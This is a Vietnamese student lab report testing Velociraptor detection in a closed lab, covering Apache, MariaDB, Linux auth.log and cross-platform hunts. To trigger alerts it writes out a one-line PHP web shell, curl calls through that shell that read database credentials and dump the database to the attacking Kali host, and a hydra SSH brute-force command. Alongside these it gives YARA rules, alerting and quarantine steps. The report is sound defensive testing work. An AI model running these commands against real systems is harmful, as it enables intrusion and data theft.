# Thử nghiệm Velociraptor trên nguồn log đa dạng: web, database, Linux và hunt toàn mạng

Phần này đáp **góp ý số 4 của thầy** (thêm log webserver, database, log Linux cho đa dạng) và
thuộc **yêu cầu 4** (thử nghiệm tính năng). Bốn kịch bản đi theo một chuỗi tấn công thật: vào
được WEB01 qua web shell (KB4, log Apache), từ web shell lấy dữ liệu DB01 (KB5, log MariaDB),
dò mật khẩu SSH vào WEB01 (KB6, log Linux `auth.log`), rồi hunt cả mạng Windows lẫn Linux một
lượt (KB7).

**Sơ đồ máy và IP cố định của lab (design.md muc 1):**

- **Kali** (máy tấn công, vùng WAN VMnet8): `10.81.11.50`
- **FW01** (tường lửa, IP phía WAN nhận DNAT): `10.81.11.130`
- **WEB01** (Ubuntu, vùng DMZ): `10.10.30.10`, client id `C.f14c074960881283`
- **DB01** (Ubuntu, vùng SERVER): `10.10.20.20`, client id `C.7cb4902ab751c615`
- **VR-SRV** (server Velociraptor, vùng SOC): `10.10.99.10`
- Em làm lại thì chạy `ip -4 a` trên máy Linux hoặc `ipconfig` trên Windows để lấy đúng IP máy
  mình trước khi gõ lệnh.

---

## KB4: Tấn công web trên WEB01, upload web shell (log Apache)

### Ý tưởng

KB2 trước đó chứng minh phản ứng trên Windows bằng khoá Run. KB4 chuyển sang Linux và sang một
nguồn log mà Velociraptor **không có luật sẵn**: log của Apache. Em tự viết hai custom artifact
(`ApacheEvents` đọc `access.log`, `WebShellExec` đọc `execve` qua auditd), rồi đi đủ một vòng:
tấn công upload web shell -> cảnh báo về Discord -> hunt YARA tìm web shell -> cách ly máy bằng
nftables.

### KB4.1. Bật monitoring hai artifact Linux và kiểm auditd (muc chuan bi)

**Bật event monitoring cho nhãn `Linux-Web`**

**[VR-SRV - GUI notebook]**
```sql
SELECT add_client_monitoring(artifact='Custom.Velolab.Linux.ApacheEvents', label='Linux-Web') FROM scope()
```

**[VR-SRV - GUI notebook]**
```sql
SELECT add_client_monitoring(artifact='Custom.Velolab.Linux.WebShellExec', label='Linux-Web') FROM scope()
```

**Kiểm luật auditd mà artifact `WebShellExec` tự cài trên WEB01**

**[WEB01 - Ubuntu]**
```bash
sudo auditctl -l
```
-> ra `-a always,exit -F arch=b64 -S execve -F key=procmon`, đúng luật `procmon` mà artifact cài.

![get_client_monitoring cua nhan Linux-Web va auditctl -l tren WEB01]()
*Hình 1. Event table nhãn Linux-Web có ApacheEvents + WebShellExec, và luật auditd procmon trên WEB01.*
-> hai artifact đã nằm dưới nhãn `Linux-Web`, luật `-S execve -F key=procmon` đã có trên máy.

[DELETE HERE]
Thao tac: [VR-SRV] chay trong notebook: SELECT * FROM get_client_monitoring() va chup bang;
          [WEB01] chay sudo auditctl -l va chup dong ket qua
Chup: hai cua so canh nhau hoac hai anh, thay ro ten hai artifact va dong -S execve
Mong doi: event table co "Custom.Velolab.Linux.ApacheEvents" va "Custom.Velolab.Linux.WebShellExec";
          auditctl in dung 1 dong procmon. Neu auditctl in "No rules" thi auditd daemon dang tranh
          socket netlink -> kiem systemctl is-active auditd phai la inactive (design.md muc 4.4)
[END OF DELETE]

**Nhận xét:** artifact `WebShellExec` em sửa ba chỗ so với bản YAML ban đầu mới chạy được (lọc
user theo `Actor.secondary` thay vì `auid`, tắt+mask auditd daemon để Velociraptor độc quyền
đọc netlink audit, và sự kiện bị gom lô mất vài giây mới lên server), chi tiết ở `design.md`
cuối muc 4.4.

### KB4.2. Tạo và gọi web shell từ Kali (muc buoc 1-3)

**Tạo web shell có chuỗi đánh dấu cho YARA**

**[Kali]**
```bash
printf '<?php /* VELOLAB-WEBSHELL */ system($_GET["c"]); ?>\n' > avatar.php
```

**[Kali]**
```bash
ls -l avatar.php
```
-> file `avatar.php` 52 byte, có chuỗi `VELOLAB-WEBSHELL` để luật YARA ở KB4.4 bắt đúng.

**Upload qua trang upload DVWA rồi gọi web shell** (DVWA để mức bảo mật `low` nên nhận file
`.php`). Em ghi `date +%s` làm mốc T0 ngay trước khi upload, rồi gọi lệnh `id`:

**[Kali]**
```bash
curl -s "http://10.81.11.130/dvwa/hackable/uploads/avatar.php?c=id"
```
-> trả `uid=33(www-data) gid=33(www-data) groups=33(www-data)` (HTTP 200), web shell chạy lệnh
dưới quyền `www-data`.

![Kali goi avatar.php?c=id tra ve uid=33 www-data]()
*Hình 2. Gọi web shell trên Kali, lệnh id chạy dưới quyền www-data của WEB01.*
-> web shell đã thực thi lệnh hệ thống trên WEB01, nguồn gọi là IP Kali `10.81.11.50`.

[DELETE HERE]
Thao tac: [Kali] tao avatar.php bang lenh printf o tren, upload no o trang
          http://10.81.11.130/dvwa/vulnerabilities/upload/ (dang nhap admin/password, Security=low),
          roi chay lenh curl ?c=id o tren
Chup: cua so terminal Kali, tu lenh curl toi dong uid=33(www-data)
Mong doi: output co "uid=33(www-data)". Neu ra trang HTML dang nhap thi chua set Security=low;
          neu ra 403/404 thi sai duong dan file da upload (doc lai duong dan trang upload tra ve)
[END OF DELETE]

### KB4.3. Cảnh báo lên Discord và độ trễ T0 -> T2 (muc do)

Ba cảnh báo tới kênh Discord: `Upload` và `WebShellCall` từ log Apache, `WebShellExec` từ auditd.
Server artifact `Alert.Discord` ghi lại mốc T0 (giờ Kali), Tc (lúc client bắt được), T2 (lúc gửi
Discord xong) để đo độ trễ.

![Kenh Discord co 3 canh bao Upload, WebShellCall, WebShellExec]()
*Hình 3. Ba cảnh báo của KB4 trên Discord: Upload, WebShellCall và WebShellExec.*
-> `[Upload][Apache] 10.81.11.50 POST /dvwa/vulnerabilities/upload/ -> 200`,
`[WebShellCall][Apache] ...avatar.php?c=id -> 200`, `[high][WebShellExec] www-data chạy sh -c -- id`.

![Bang Alert.Discord cot T0 Tc T2 cho 3 hang]()
*Hình 4. Bảng Alert.Discord với các cột T0, Tc, T2 của ba cảnh báo.*
-> đo lần này: Upload về Discord sau khoảng 19s kể từ T0, WebShellCall khoảng 21s,
WebShellExec khoảng 24s (chậm hơn vì auditd gom lô sự kiện execve).

[DELETE HERE]
Thao tac: [Discord] mo kenh nhan canh bao, chup 3 tin cua KB4;
          [VR-SRV] mo artifact Custom.Velolab.Alert.Discord, chup bang co cot T0,Tc,T2 cua 3 hang nay
Chup: tin Discord co ca 3 nhan [Upload] [WebShellCall] [WebShellExec]; bang co cot HttpStatus=200
Mong doi: SrcIP trong tin la 10.81.11.50 (IP Kali that, DNAT giu nguon). Neu SrcIP la IP FW01
          (10.81.11.130) thi DNAT dang kem SNAT, phai sua nftables de giu IP nguon.
          Neu co Upload/WebShellCall ma thieu WebShellExec thi cho >= 2 phut (auditd gom lo)
[END OF DELETE]

### KB4.4. Hunt YARA tìm web shell trên mọi máy Linux (muc buoc 4-5)

Chạy hunt `Generic.Detection.Yara.Glob` với `PathGlob` là `/var/www/**`, nhắm theo `os=linux`
(không lọc nhãn), kèm luật YARA bắt chuỗi đánh dấu và các hàm thực thi lệnh của PHP:

**[Luật YARA, dán vào tham số của `Generic.Detection.Yara.Glob`]**
```
rule Velolab_PHP_WebShell
{
  strings:
    $m = "VELOLAB-WEBSHELL"
    $s1 = "system($_GET"
    $s2 = "shell_exec("
    $s3 = "passthru("
  condition:
    $m or any of ($s*)
}
```

![Ket qua hunt YARA 2 may Linux, WEB01 7 hang DB01 0 hang]()
*Hình 5. Hunt YARA trên hai máy Linux: WEB01 có 7 file khớp, DB01 không có.*
-> WEB01 trả 7 file: `avatar.php` (52 byte, web shell em đặt) cộng 6 file nguồn của chính DVWA
chứa `system($_GET`/`shell_exec(`/`passthru(`; DB01 0 hàng; hunt xong 2/2 máy khoảng 11s.

[DELETE HERE]
Thao tac: [VR-SRV] vao Hunt Manager, mo hunt Generic.Detection.Yara.Glob da chay, xem tab Results
          gom theo Fqdn; mo flow WEB01 xem phan Uploaded Files co avatar.php
Chup: bang ket qua thay cot Fqdn=web01 7 hang (co avatar.php) va DB01 khong co hang
Mong doi: avatar.php nam trong danh sach. 6 file nguon DVWA cung khop la dung: luat bat ca
          ham thuc thi lenh, ma file nguon DVWA co san cac ham do. Neu DB01 cung ra hang thi
          luat bat nham, siet lai $strings
[END OF DELETE]

**Nhận xét:** luật YARA bắt đúng web shell em đặt, nhưng bắt thêm 6 file nguồn DVWA vì chúng có
sẵn các hàm `system`/`shell_exec`/`passthru`. Đây là đặc tính của luật generic chứ không phải
lỗi: muốn chỉ ra đúng file em đặt thì để điều kiện chỉ còn `$m` (chuỗi đánh dấu).

### KB4.5. Cách ly WEB01 bằng nftables rồi gỡ (muc buoc 6)

Chạy `Linux.Remediation.Quarantine` trên WEB01, kiểm bằng `curl` từ Kali qua WAN, rồi gỡ bằng
`RemovePolicy`:

**[Kali]**
```bash
curl -s -o /dev/null -w '%{http_code}\n' --max-time 5 "http://10.81.11.130/dvwa/login.php"
```
-> trước cách ly in `200`, trong cách ly in `000` (hết giờ, WAN bị cắt), sau khi gỡ in `200` lại.

![Kali curl http_code 200 roi 000 roi 200 qua 3 lan]()
*Hình 6. Kiểm cách ly từ Kali: 200 (trước) -> 000 (trong cách ly) -> 200 (sau khi gỡ).*
-> cách ly chặn mọi kết nối trừ VR-SRV:8000, nên web ngừng phục vụ (`000`) mà máy vẫn báo cáo về
server; gỡ xong web chạy lại.

[DELETE HERE]
Thao tac: [VR-SRV] chay Linux.Remediation.Quarantine tren WEB01, cho flow FINISHED;
          [Kali] chay lenh curl o tren 1 lan truoc, 1 lan trong luc cach ly, 1 lan sau RemovePolicy;
          [VR-SRV] trong luc cach ly xem WEB01 van Online (cot Last Seen vua moi)
Chup: terminal Kali thay day 3 ma 200 / 000 / 200; va man hinh VR-SRV thay WEB01 con Online
Mong doi: trong cach ly curl ra 000 va WEB01 van online voi VR-SRV. Neu curl ra 200 thi bang
          vrr_quarantine_table chua tao (doc sudo nft list tables tren WEB01).
          Luu y: cach ly chan ca SSH vao WEB01, muon vao lai phai doi RemovePolicy
[END OF DELETE]

**Nhận xét (đánh đổi cần ghi):** cách ly làm website ngừng phục vụ và cắt cả SSH vào máy; bảng
`vrr_quarantine_table` chỉ chừa đường WEB01 <-> VR-SRV:8000 để còn gỡ cách ly từ xa được.

### KB4.6. Kiểm âm: request thường không bị bắt nhầm (muc kiem)

**[Kali]**
```bash
curl -s -o /dev/null -w '%{http_code}\n' "http://10.81.11.130/dvwa/login.php"
```
-> `login.php` trả `200`, và artifact `ApacheEvents` sinh **0 hàng** cho request này -> luật chỉ
bắt upload và lệnh web shell, không bắt nhầm trang đăng nhập bình thường.

---

## KB5: Từ web shell sang database DB01 (log MariaDB)

### Ý tưởng

KB4 vào được WEB01 và chạy lệnh dưới quyền `www-data`. KB5 dùng đúng web shell đó để lấy dữ
liệu DB01: đọc file cấu hình DVWA lấy mật khẩu database, rồi `mariadb-dump`. Nguồn log mới là
**general log của MariaDB** (custom artifact `MariaDBEvents`), và điểm nhấn là **ghép sự kiện
hai máy** WEB01 và DB01 vào một dòng thời gian trong notebook bằng `chain()`.

### KB5.1. Bật monitoring database và thử một lần đăng nhập sai (muc chuan bi)

**[VR-SRV - GUI notebook]**
```sql
SELECT add_client_monitoring(artifact='Custom.Velolab.Linux.MariaDBEvents', label='Linux-DB') FROM scope()
```

Thử một lần đăng nhập sai từ WEB01 để kiểm artifact có bắt `Access denied` không:

**[WEB01 - Ubuntu]**
```bash
mariadb -h 10.10.20.20 -u dvwa -pwrong -e "select 1"
```
-> `ERROR 1045 (28000): Access denied for user 'dvwa'@'10.10.30.10' (using password: YES)`, và
Discord có `[AuthFail][MariaDB] ... Access denied for user 'dvwa'@'10.10.30.10'`.

![Discord AuthFail MariaDB tu lan dang nhap sai]()
*Hình 1. Một lần đăng nhập MariaDB sai từ WEB01 sinh cảnh báo AuthFail trên Discord.*
-> general log của DB01 ghi `Access denied`, artifact `MariaDBEvents` gắn nhãn `AuthFail` và đẩy
về Discord với IP nguồn `10.10.30.10` (WEB01).

[DELETE HERE]
Thao tac: [WEB01] chay lenh mariadb -pwrong o tren; [Discord] chup tin AuthFail vua toi
Chup: tin Discord co nhan [AuthFail][MariaDB] va chuoi 'dvwa'@'10.10.30.10'
Mong doi: co tin AuthFail. Neu co hang trong source ma khong toi Discord thi sau khi bat artifact
          CLIENT_EVENT moi phai lam cut_queue (rm roi add lai Alert.Discord) de watch_monitoring
          dang ky lai nguon moi
[END OF DELETE]

### KB5.2. Đọc cấu hình, thử mật khẩu sai, dump database (muc buoc 1-3)

**Đọc file cấu hình DVWA qua web shell để lấy mật khẩu database:**

**[Kali]**
```bash
curl -s "http://10.81.11.130/dvwa/hackable/uploads/avatar.php?c=cat+/var/www/html/dvwa/config/config.inc.php"
```
-> đọc được `db_server = 10.10.20.20`, `db_user = dvwa`, và dòng `db_password` (em che khi lưu
bằng chứng).

**Dump toàn bộ database bằng mật khẩu vừa đọc:**

**[Kali]**
```bash
curl -s "http://10.81.11.130/dvwa/hackable/uploads/avatar.php?c=mariadb-dump+-h+10.10.20.20+-u+dvwa+-p<mat_khau>+dvwa" -o dump.sql
```

**[Kali]**
```bash
ls -l dump.sql
head -3 dump.sql
```
-> `dump.sql` khoảng 5,7 KB (khác 0), dòng đầu là `-- MariaDB dump 10.19  Distrib 10.11.14-MariaDB`
chứ không phải thông báo lỗi -> dump thành công.

![Kali doc config.inc.php va dump.sql head]()
*Hình 2. Đọc config DVWA qua web shell và kết quả dump.sql (dòng đầu là comment của mariadb-dump).*
-> lấy được mật khẩu database từ file cấu hình rồi dump trọn database `dvwa` ra Kali, xác nhận
bằng dòng comment của công cụ dump ở đầu file.

[DELETE HERE]
Thao tac: [Kali] chay lenh curl doc config o tren, roi lenh mariadb-dump, roi ls -l va head -3 dump.sql
Chup: terminal Kali thay db_server/db_user, va ls -l dump.sql khac 0 + dong "-- MariaDB dump"
CHE: boi den dong db_password trong anh config va phan -p<mat_khau> trong lenh dump truoc khi nop
Mong doi: dump.sql khac 0 va head la comment mariadb-dump. Neu dump.sql nho va noi dung la loi thi
          FW01 dang chan DMZ -> DB01:3306 hoac user dvwa khong duoc phep tu WEB01
[END OF DELETE]

### KB5.3. Xác nhận dấu dump trong general log (muc buoc 4)

**[DB01 - Ubuntu]**
```bash
sudo grep -c SQL_NO_CACHE /var/log/mysql/mysql.log
```
-> ra `4`: `mariadb-dump` chèn `SELECT /*!40001 SQL_NO_CACHE */ ... FROM <bảng>` cho cả bốn bảng
DVWA (`access_log`, `guestbook`, `security_log`, `users`), nên luật `DumpTool` của artifact khớp
đúng, không phải đổi mẫu.

### KB5.4. Dòng thời gian liên máy bằng chain() (muc buoc 5)

Ghép ba nguồn (Apache của WEB01, auditd của WEB01, general log của DB01) vào một bảng xếp theo
thời gian:

**[VR-SRV - GUI notebook]**
```sql
SELECT * FROM chain(
  web={ SELECT Tc AS Time, 'WEB01 apache' AS Host, Tag + ' ' + Request AS Event
        FROM source(artifact='Custom.Velolab.Linux.ApacheEvents', client_id='C.f14c074960881283') },
  exec={ SELECT Tc AS Time, 'WEB01 auditd' AS Host, CmdLine AS Event
         FROM source(artifact='Custom.Velolab.Linux.WebShellExec', client_id='C.f14c074960881283') },
  db={ SELECT Tc AS Time, 'DB01 mariadb' AS Host, Tag + ' ' + Line AS Event
       FROM source(artifact='Custom.Velolab.Linux.MariaDBEvents', client_id='C.7cb4902ab751c615') })
ORDER BY Time
```

![Bang chain() dong thoi gian WEB01 -> DB01]()
*Hình 3. Dòng thời gian liên máy: web shell call -> cat config -> AuthFail -> mariadb-dump -> DumpTool.*
-> bảng xếp đúng thứ tự tấn công: `WebShellCall` (WEB01 apache) -> `www-data chạy cat config`
(WEB01 auditd) -> `AuthFail` (DB01) -> `www-data chạy mariadb-dump` -> `DumpTool` với
`SQL_NO_CACHE` và `SchemaEnum` trên `information_schema` (DB01).

[DELETE HERE]
Thao tac: [VR-SRV] chay truy van chain() o tren trong notebook (dien client_id WEB01 va DB01
          nhu tren), chup bang ket qua sau khi ORDER BY Time
Chup: bang thay cac dong Host=WEB01 apache / WEB01 auditd / DB01 mariadb xen ke theo thoi gian,
      co dong DumpTool mang SQL_NO_CACHE
Mong doi: co day du cat config -> AuthFail -> mariadb-dump -> DumpTool. Neu thieu dong DumpTool
          du KB5.3 dem duoc 4 thi luat regex hoac duong dan log trong artifact sai
[END OF DELETE]

**Nhận xét:** `chain()` cho phép đọc nhiều `source()` của nhiều máy trong một truy vấn và ghép
thành một mạch sự kiện: đây là cách Velociraptor liên kết hành vi giữa WEB01 và DB01 mà không
cần gom log tập trung từ trước.

---

## KB6: SSH brute force vào WEB01 (log Linux)

### Ý tưởng

KB4 và KB5 dùng custom artifact cho log không có luật sẵn. KB6 làm ngược lại: dùng **artifact có
sẵn** của Velociraptor (`Linux.Events.SSHBruteforce` để cảnh báo, `Linux.Syslog.SSHLogin` để điều
tra ngược) trên `auth.log`, cho thấy thư viện sẵn có cũng phủ được log Linux. Em mở tạm DNAT
WAN:22 -> WEB01 để Kali dò mật khẩu bằng hydra.

### KB6.1. Kiểm ba điều kiện của artifact và mở tạm cổng 22 (muc chuan bi)

Artifact `SSHBruteforce` phụ thuộc định dạng thời gian `auth.log`, nên em kiểm trước:

**[WEB01 - Ubuntu]**
```bash
sudo head -n 3 /var/log/auth.log
sudo sshd -T | grep -i passwordauthentication
```
-> `auth.log` ghi dạng **ISO** (`2026-11-16T05:03:09.421111+00:00`), nên artifact phải dùng
`SSHGrok` = `%{TIMESTAMP_ISO8601:timestamp}` (đúng như dự kiến từ T2.5); `passwordauthentication`
ra `yes` nên log sẽ có dòng `method = password` để artifact khớp.

**Bật artifact và mở tạm DNAT WAN:22** (từ FW01), kiểm từ Kali:

**[Kali]** - cần `ncat` (gói `nmap` hoặc `ncat`), kiểm bằng `which nc`
```bash
nc -zv -w 3 10.81.11.130 22
```
-> `(UNKNOWN) [10.81.11.130] 22 (ssh) open` -> đường DNAT tới WEB01:22 đã thông.

![head auth.log ISO, sshd passwordauth yes, nc 22 open]()
*Hình 1. auth.log định dạng ISO, sshd cho đăng nhập mật khẩu, cổng 22 qua DNAT đã mở.*
-> ba điều kiện của artifact đều đạt: log đúng định dạng grok ISO, sshd nhận mật khẩu, cổng 22 thông.

[DELETE HERE]
Thao tac: [WEB01] chay head auth.log va sshd -T o tren; [Kali] chay nc -zv o tren
Chup: output head thay dong bat dau "2026-...T...+00:00", dong passwordauthentication yes,
      va dong nc "(ssh) open"
Mong doi: auth.log la ISO -> SSHGrok dung TIMESTAMP_ISO8601. Neu auth.log bat dau dang
          "Nov 16 05:03:09" (SYSLOGTIMESTAMP) thi doi lai mau grok. Neu passwordauthentication no
          thi drop-in 00-velolab-kb6.conf chua thang 50-cloud-init (sshd lay gia tri dau tien)
[END OF DELETE]

### KB6.2. Brute force bằng hydra và nhận cảnh báo (muc buoc 1, 3)

**[Kali]** - cần `hydra` (gói `hydra`), kiểm bằng `which hydra`
```bash
hydra -l velotest -P wordlist.txt -t 4 ssh://10.81.11.130
```
-> `[22][ssh] host: 10.81.11.130   login: velotest   password: velolab571`,
`1 of 1 target successfully completed, 1 valid password found` -> dò ra mật khẩu đúng ở cuối
wordlist.

![hydra ra login velotest password tren Kali]()
*Hình 2. hydra dò ra mật khẩu đúng của velotest qua SSH.*
-> hydra thử hết wordlist và báo tìm được một mật khẩu hợp lệ cho `velotest`.

![Discord SSHBruteforce velotest sau N lan sai]()
*Hình 3. Cảnh báo SSHBruteforce trên Discord sau khi hydra dò nhiều lần sai.*
-> `[high][SSHBruteforce] velotest từ 10.81.11.50 sau 4 lần sai` rồi `... sau 9 lần sai`: artifact
đếm số lần sai trong cache và bắn khi vượt ngưỡng.

[DELETE HERE]
Thao tac: [Kali] chay hydra o tren (wordlist co mat khau dung o cuoi); [Discord] chup tin SSHBruteforce
Chup: terminal Kali thay dong "login: velotest  password: ..." + "1 valid password found";
      tin Discord co nhan [high][SSHBruteforce] va "velotest tu 10.81.11.50"
Mong doi: co ca hydra bao dang nhap duoc va tin SSHBruteforce. Neu hydra duoc ma khong co canh bao
          thi kiem lai dieu kien o KB6.1 (dinh dang auth.log, passwordauthentication)
[END OF DELETE]

### KB6.3. Điều tra ngược bằng Linux.Syslog.SSHLogin và đóng cổng 22 (muc buoc 2, 4)

Chạy artifact có sẵn `Linux.Syslog.SSHLogin` (cũng đổi `SSHGrok` sang ISO), gom theo IP và kết quả:

**[VR-SRV - GUI notebook]**
```sql
SELECT IP, Result, count() AS N FROM source(artifact='Linux.Syslog.SSHLogin', client_id='C.f14c074960881283') GROUP BY IP, Result
```
-> `10.81.11.50 Failed=11` và `10.81.11.50 Accepted=3`: thấy rõ chuỗi thử sai rồi đăng nhập được
từ IP Kali.

![Bang GROUP BY IP Result: Failed 11, Accepted 3]()
*Hình 4. Điều tra ngược bằng SSHLogin: 11 lần Failed và 3 lần Accepted từ IP Kali.*
-> từ một artifact có sẵn, đếm được số lần đăng nhập sai và thành công theo IP mà không cần viết
thêm luật.

Đóng tạm DNAT:22 và kiểm lại từ Kali:

**[Kali]**
```bash
nc -zv -w 3 10.81.11.130 22
```
-> `Connection timed out` -> cổng 22 đã đóng lại sau khi điều tra xong.

[DELETE HERE]
Thao tac: [VR-SRV] chay SSHLogin GROUP BY o tren, chup bang; [Kali] sau khi dong DNAT chay lai nc -zv
Chup: bang co hang 10.81.11.50 Failed va Accepted; terminal Kali thay "Connection timed out"
Mong doi: co ca hang Failed va mot hang Accepted tu IP Kali; sau khi dong, nc het gio hoac bi tu choi
[END OF DELETE]

### KB6.4. Kiểm âm: dưới ngưỡng thì không cảnh báo (muc kiem)

Tạo user mới `velotest2` (cache đếm sai bằng 0), chỉ sai 1 lần rồi đăng nhập đúng:
-> **0 cảnh báo** `SSHBruteforce` mang `velotest2` (1 lần sai <= ngưỡng `MinimumFailedLogins`=2).
Phải dùng user mới vì `velotest` đã dính nhiều lần sai ở KB6.2 còn trong cache, nếu dùng lại sẽ
vẫn bắn.

**Nhận xét:** artifact `SSHBruteforce` đếm **tổng** số lần sai còn trong cache của một user, nên
phép kiểm âm phải dùng user chưa có lần sai nào mới tách bạch được ngưỡng.

---

## KB7: Hunt toàn mạng đa hệ điều hành và đo tốc độ hunt

### Ý tưởng

Các KB trước mỗi lần chỉ dò một máy hoặc một hệ điều hành. KB7 hunt **cả mạng một lượt**: một
IOC trên mọi máy Windows và Linux, đo thời gian hunt của máy online ngay so với máy bật muộn
(chứng minh hunt chờ máy offline), rồi triage log cũ bằng Sigma. Buổi 3 bật đủ bảy máy.

### KB7.1. Hunt một IOC trên cả Windows lẫn Linux, WIN-02 tắt trước (phan 7a)

IOC gồm hai dấu vết: marker `C:\Users\Public\svc-cache.dat` của KB2 trên Windows và web shell
`avatar.php` của KB4 trên WEB01. Vì glob `C:\...` và `/var/www` không gộp được, em tách **hai
hunt** `Generic.Detection.Yara.Glob` theo `os=windows` và `os=linux`. Để WIN-02 tắt mười phút
đầu, tạo hunt, đọc `total_clients_scheduled`, rồi bật WIN-02 lên xem flow nó tới sau.

Lúc WIN-02 còn tắt:

![Hunt Windows va Linux: Scheduled=2, ket qua moi may]()
*Hình 1. Hai hunt lúc WIN-02 còn tắt: mỗi hunt Scheduled=2, WIN-01 và WEB01 có kết quả.*
-> hunt Windows (`H.DBTDN2M3I88A2`) `Scheduled=2`, WIN-01 trả 1 file
`C:\Users\Public\svc-cache.dat`, DC01 0; hunt Linux (`H.DBTDN2G3DVT7E`) `Scheduled=2`, WEB01 trả
7 file (`avatar.php` + 6 file nguồn DVWA), DB01 0.

[DELETE HERE]
Thao tac: [VR-SRV] mo hai hunt YARA da chay, chup tab Overview (thay Scheduled) va tab Results
          (gom theo Fqdn) cua ca hai hunt, luc nay chua bat WIN-02
Chup: hai hunt, thay Scheduled=2 va bang ket qua WIN-01 1 hang / WEB01 7 hang / DC01,DB01 0 hang
Mong doi: WIN-01 va WEB01 co hang, DC01/DB01 khong. Neu WIN-02 cung co hang sau nay thi luat bat
          nham file he thong
[END OF DELETE]

### KB7.2. Bật WIN-02, đo thời gian hunt chờ máy offline

Sau mười phút bật WIN-02, đọc lại hunt bằng `hunt_flows()` và tính khoảng từ lúc tạo hunt tới lúc
flow xong của từng nhóm máy:

**[VR-SRV - GUI notebook]**
```sql
SELECT * FROM hunt_flows(hunt_id='H.DBTDN2M3I88A2')
```

![Thoi gian hunt: online 0.17-0.26s, WIN-02 muon 454s]()
*Hình 2. Khoảng thời gian hoàn tất flow: máy online ngay 0,17-0,26s, WIN-02 bật muộn 454,3s.*
-> sau khi bật WIN-02, `Scheduled=3`; nhóm online ngay (WIN-01, DC01) xong trong 0,17-0,26s, còn
WIN-02 (bật muộn) tới 454,3s; WIN-02 có flow nhưng **0 hàng YARA** vì nó là clone sạch trước khi
có marker.

[DELETE HERE]
Thao tac: [VR-SRV] chay hunt_flows(hunt_id='...') trong notebook, tinh (active_time - create_time)/1e6
          cho tung flow, tach nhom online va WIN-02; chup bang ket qua va flow cua WIN-02
Chup: bang thay WIN-02 co flow FINISHED nhung 0 hang, va so giay cua nhom online nho vs WIN-02 lon
Mong doi: WIN-02 co flow sau khi bat. Neu WIN-02 khong co flow sau khi bat len thi hunt da het han,
          doc truong Expires cua hunt
[END OF DELETE]

**Nhận xét:** đây là cách đo trực tiếp tính "hunt chờ máy offline": hunt vẫn giữ việc cho WIN-02
và giao ngay khi máy nối lại, nên flow của nó xong muộn hơn hẳn nhóm online (454s so với dưới 1s).

### KB7.3. Triage log cũ bằng Sigma trên Windows và Linux (phan 7b)

Chạy `Windows.Hayabusa.Rules` trên WIN-01, WIN-02, DC01 và `Linux.Sigma.Triage` trên WEB01, DB01,
gom theo `Title`:

![Hayabusa GROUP BY Title: luat khoa Run ap dao o WIN-01]()
*Hình 3. Hayabusa gom theo Title: các luật sửa khoá Run áp đảo ở WIN-01.*
-> trên WIN-01: `Autorun Keys Modification 2` = 2242, `CurrentVersion Autorun Keys Modification 2`
= 1128, `Direct Autorun Keys Modification 2` = 1128, `Potential Persistence Attempt Via Run Keys`
= 1128, đúng dấu vết persistence khoá Run của KB2.

[DELETE HERE]
Thao tac: [VR-SRV] mo hunt Hayabusa da chay, notebook GROUP BY Computer,Title; chup cac hang
          khoa Run cua WIN-01 (so N lon)
Chup: bang thay WIN-01 co Autorun Keys Modification ~2242 va cac luat Run Keys ~1128
Mong doi: luat khoa Run noi bat o WIN-01 bang LUONG. Luu y luat "Autorun Keys Modification" la luat
          chung nen WIN-02 (1/11) va DC01 (4) cung co vai hang -> phan biet bang so luong, khong
          phai bang ten luat
[END OF DELETE]

**Hai chỗ lệch "Mong đợi" (ghi thật):**

- Luật `Autorun Keys Modification` là luật Sigma **chung**, bắn trên mọi máy có sửa khoá Run kể cả
  hợp lệ, nên "WIN-02 không có" không đúng tuyệt đối (WIN-02 ra 1 và 11, DC01 ra 4). Phân biệt KB2
  phải theo **lượng/Details**, không theo tên luật: WIN-01 ra tới 2242 còn WIN-02 chỉ 1-11.
- Hayabusa còn đọc được tên máy gốc trong EVTX cũ trước khi đổi tên (`WIN-6IATEV33ECK`,
  `WIN-P3BCN7326QF`), nên bảng có thêm vài hàng mang tên lạ, đó là cùng máy ở giai đoạn trước
  khi join domain.

### KB7.4. Kiểm Sigma Linux ra 0 hàng là thật, không phải lỗi

`Linux.Sigma.Triage` trên WEB01 và DB01 trả **0 hàng**. Trước khi kết luận, em kiểm công cụ có
thật sự làm việc không:

- Flow `FINISHED`, `total_collected_rows=0`, `artifacts_with_results=[]`, **không có `_Error`**.
- `/var/log` của WEB01 đọc được: `auth.log` có 13 dòng `Failed password` + 5 `Accepted` của KB6,
  `audit.log` 160 KB của KB4.
- Chạy lại với `RuleLevel=All`, `RuleStatus=All Rules` (flow `F.DBTE1F49LQ6DO`) vẫn 0 hàng.

![Flow Linux.Sigma.Triage FINISHED 0 hang, log van co du lieu]()
*Hình 4. Sigma Linux chạy xong 0 hàng trong khi auth.log vẫn có đủ dòng Failed/Accepted.*
-> công cụ chạy đúng và log có dữ liệu, nên 0 hàng là kết quả thật: bộ luật Sigma Linux của
Velociraptor hẹp và brute-force SSH là luật **correlation** (đếm số lần sai) mà `sigma()` của
Velociraptor không làm, nên 13 lần sai không kích luật đơn-sự-kiện nào.

[DELETE HERE]
Thao tac: [VR-SRV] mo flow Linux.Sigma.Triage tren WEB01, chup phan Overview thay FINISHED va
          total_collected_rows=0; mo mot flow doc /var/log hoac Linux.Syslog.SSHLogin cho thay
          auth.log that su co dong Failed/Accepted
Chup: man hinh flow Sigma 0 hang (FINISHED, khong _Error) canh bang SSHLogin co 13 Failed + 5 Accepted
Mong doi: flow FINISHED khong loi va log co du lieu -> 0 hang la that. Neu flow co _Error thi moi la
          loi ky thuat (quyen doc /var/log, thieu rule)
[END OF DELETE]

**Nhận xét:** KB7 cho thấy một bất đối xứng độ phủ đáng ghi của hệ sinh thái: phía Windows có
Hayabusa với hàng trăm luật bắn trên cùng tập log, phía Linux bộ luật Sigma mỏng hơn nhiều nên
cùng một tấn công (brute-force SSH) lại không hiện qua `Linux.Sigma.Triage`, phải bắt bằng
artifact `Linux.Events.SSHBruteforce` ở KB6.

---

## Đối chiếu với đề và góp ý thầy

- **Góp ý số 4 (log đa dạng):** KB4 log webserver Apache, KB5 log database MariaDB, KB6 log Linux
  `auth.log`, cộng auditd (`execve`) ở KB4/KB5: đủ bốn nguồn log mới ngoài Sysmon của phần Windows.
- **Yêu cầu 4 (thử nghiệm tính năng):** mỗi KB chạy thật ra cảnh báo/kết quả hunt, có bằng chứng
  trong `evidence/KB4`..`KB7`.
- **Tính năng Velociraptor đã thể hiện:** custom VQL cho log không có luật sẵn (KB4, KB5), artifact
  có sẵn (KB6), hunt đa hệ điều hành và đo tốc độ hunt chờ máy offline (KB7), ghép sự kiện liên máy
